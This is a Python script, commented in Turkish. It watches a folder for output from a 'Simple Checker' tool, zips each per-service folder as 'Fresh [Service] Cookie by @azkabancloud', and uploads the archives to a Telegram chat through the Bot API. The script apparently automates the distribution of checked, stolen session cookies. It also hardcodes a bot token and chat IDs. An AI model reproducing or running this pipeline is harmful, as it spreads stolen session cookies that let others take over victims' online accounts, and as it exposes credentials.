import sys
import subprocess
import os

# ================= OTOMATİK PIP KURULUMU =================
def paket_kontrol_ve_indir():
    """Gerekli pip paketlerini kontrol eder, eksikse otomatik indirir."""
    gerekli_paketler = ["requests"]
    
    for paket in gerekli_paketler:
        try:
            __import__(paket)
        except ImportError:
            print(f"[*] '{paket}' kütüphanesi eksik. Otomatik indiriliyor...")
            try:
                subprocess.check_call([sys.executable, "-m", "pip", "install", paket])
                print(f"[BAŞARILI] '{paket}' başarıyla kuruldu.")
            except subprocess.CalledProcessError:
                print(f"[HATA] '{paket}' kurulamadı. Lütfen manuel olarak 'pip install {paket}' komutunu çalıştırın.")
                sys.exit(1)

# Kurulum fonksiyonunu çalıştır
paket_kontrol_ve_indir()
# =========================================================

import time
import zipfile
import requests
import shutil

# ================= KONFİGÜRASYON =================
# İzlenecek ana dizin (Simple Checker 4.4.5'in bulunduğu yol)
IZLENEN_DIZIN = r"C:\Users\Administrator\Downloads\Simple Checker 4.4.5"

# Telegram Bot Bilgileri
BOT_TOKEN = "9201797806:AAGj-k0EHJyvXRYv8DZlJ3rui3Hkz_5515U"
CHAT_ID = "-1004398472199"
USER_ID = "9228613493" # Loglama veya yetki kontrolü için

# =================================================

def telegrama_gonder(dosya_yolu, caption_metni):
    """ZIP dosyasını Telegram kanalına/grubuna gönderir."""
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
    
    try:
        with open(dosya_yolu, "rb") as f:
            files = {"document": f}
            data = {
                "chat_id": CHAT_ID,
                "caption": caption_metni
            }
            
            print(f"[*] Telegram'a gönderiliyor: {caption_metni}")
            response = requests.post(url, data=data, files=files, timeout=120)
            
            if response.status_code == 200:
                print(f"[BAŞARILI] Gönderim tamamlandı: {caption_metni}")
                return True
            else:
                print(f"[HATA] Telegram API yanıtı: {response.status_code} - {response.text}")
                return False
    except Exception as e:
        print(f"[HATA] Gönderim sırasında istisna oluştu: {e}")
        return False

def klasoru_zip_yap(klasor_yolu, cikti_zip_yolu):
    """Belirtilen klasörü ZIP dosyası haline getirir."""
    try:
        with zipfile.ZipFile(cikti_zip_yolu, 'w', zipfile.ZIP_DEFLATED) as zipf:
            for kok, _, dosyalar in os.walk(klasor_yolu):
                for dosya in dosyalar:
                    tam_yol = os.path.join(kok, dosya)
                    # ZIP içinde klasör yapısını koru
                    arcname = os.path.relpath(tam_yol, os.path.dirname(klasor_yolu))
                    zipf.write(tam_yol, arcname)
        return True
    except Exception as e:
        print(f"[HATA] ZIP oluşturulamadı ({klasor_yolu}): {e}")
        return False

def main():
    print(f"[*] Bot Başlatıldı. Yetkili ID: {USER_ID}")
    print(f"[*] İzlenen dizin: {IZLENEN_DIZIN}")
    print("[*] Yeni klasörler bekleniyor... (Durdurmak için Ctrl+C)")

    # Daha önce işlenen klasörleri hafızada tut (tekrar işlenmesini önlemek için)
    islenen_klasorler = set()

    while True:
        try:
            if not os.path.exists(IZLENEN_DIZIN):
                print(f"[UYARI] Hedef dizin bulunamadı: {IZLENEN_DIZIN}")
                time.sleep(10)
                continue

            # Ana dizindeki tüm öğeleri listele
            for oge in os.listdir(IZLENEN_DIZIN):
                tam_yol = os.path.join(IZLENEN_DIZIN, oge)

                # Sadece klasörleri ve daha önce işlenmemiş olanları seç
                if os.path.isdir(tam_yol) and tam_yol not in islenen_klasorler:
                    
                    # Klasörün adının "Simple Checker" ile başlayıp başlamadığını kontrol et
                    if "[Simple Checker]" in oge:
                        print(f"\n[+] Yeni klasör algılandı: {oge}")
                        
                        # Klasörün tamamen dolması için kısa bir süre bekle
                        print("[*] Klasör içeriğinin oturması bekleniyor (5 saniye)...")
                        time.sleep(5)

                        # Bu yeni klasörün içindeki servis klasörlerini bul
                        alt_ogeler = os.listdir(tam_yol)
                        servis_klasorleri = [alt for alt in alt_ogeler if os.path.isdir(os.path.join(tam_yol, alt))]

                        if not servis_klasorleri:
                            print(f"[!] Klasör boş, işlem yapılmadı: {oge}")
                            islenen_klasorler.add(tam_yol)
                            continue

                        # Her bir servis klasörü için işlem yap
                        for servis in servis_klasorleri:
                            servis_yolu = os.path.join(tam_yol, servis)
                            
                            # İstenilen isim formatı: Fresh [ServisAdı] Cookie by @azkabancloud
                            zip_ismi = f"Fresh {servis} Cookie by @azkabancloud.zip"
                            zip_yolu = os.path.join(IZLENEN_DIZIN, zip_ismi)

                            print(f"[*] ZIP oluşturuluyor: {zip_ismi}")
                            
                            if klasoru_zip_yap(servis_yolu, zip_yolu):
                                # ZIP başarıyla oluştuysa Telegram'a gönder
                                caption = f"Fresh {servis} Cookie by @azkabancloud"
                                if telegrama_gonder(zip_yolu, caption):
                                    # Gönderim başarılıysa geçici zip dosyasını sil
                                    os.remove(zip_yolu)
                                else:
                                    print(f"[!] Gönderim başarısız oldu, ZIP silinmedi: {zip_ismi}")
                            else:
                                print(f"[!] ZIP oluşturulamadı: {servis}")

                        # Tüm servisler işlendikten sonra ana klasörü işlenmiş olarak işaretle
                        islenen_klasorler.add(tam_yol)
                        print(f"[*] {oge} klasörü için tüm işlemler tamamlandı.")

            time.sleep(3) # Döngüyü yavaşlat

        except KeyboardInterrupt:
            print("\n[*] Kullanıcı tarafından durduruldu. Çıkış yapılıyor.")
            break
        except Exception as e:
            print(f"[HATA] Ana döngüde beklenmeyen hata: {e}")
            time.sleep(5)

if __name__ == "__main__":
    main()
